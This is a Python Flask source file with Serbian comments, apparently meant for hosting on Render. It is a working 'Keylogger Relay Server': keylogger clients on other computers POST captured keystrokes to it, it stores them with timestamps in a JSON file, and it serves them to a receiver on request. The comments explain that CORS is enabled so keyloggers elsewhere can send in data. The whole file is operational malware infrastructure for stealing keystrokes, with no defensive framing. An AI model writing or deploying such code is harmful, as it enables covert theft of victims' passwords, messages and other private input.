import os
import json
import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS

app = Flask(__name__)
CORS(app)  # Ovo je važno da bi keylogger mogao da šalje podatke sa drugog računara

# Putanja do fajla gde ćemo čuvati logove na Renderu
LOG_FILE = "logs.json"

def load_logs():
    """Učitava postojeće logove iz fajla"""
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, "r", encoding='utf-8') as f:
            return json.load(f)
    return []

def save_logs(logs):
    """Čuva logove u fajl"""
    with open(LOG_FILE, "w", encoding='utf-8') as f:
        json.dump(logs, f, indent=2, ensure_ascii=False)

@app.route('/log', methods=['POST'])
def receive_log():
    """Keylogger šalje podatke ovde"""
    try:
        data = request.get_data(as_text=True)
        if not data:
            return "Empty", 400

        logs = load_logs()
        timestamp = datetime.datetime.now().isoformat()
        logs.append({
            'timestamp': timestamp,
            'data': data
        })
        save_logs(logs)
        print(f"Primljeno: {data[:100]}...")  # Ovo će se videti u logovima na Renderu
        return "OK", 200
    except Exception as e:
        print(f"Greška: {e}")
        return "Error", 500

@app.route('/logs', methods=['GET'])
def get_logs():
    """Prijemnik povlači sve logove"""
    logs = load_logs()
    # Nakon što prijemnik preuzme logove, možemo ih obrisati sa servera
    # Ovo je opciono, ali sprečava gomilanje. Ako želiš da ih čuvaš, izbriši sledeće dve linije.
    # save_logs([])
    return jsonify(logs)

@app.route('/')
def home():
    return "Keylogger Relay Server radi!"

if __name__ == '__main__':
    # Važno: Render zahteva da se bind-ujemo na 0.0.0.0 i da koristimo PORT iz okruženja
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)
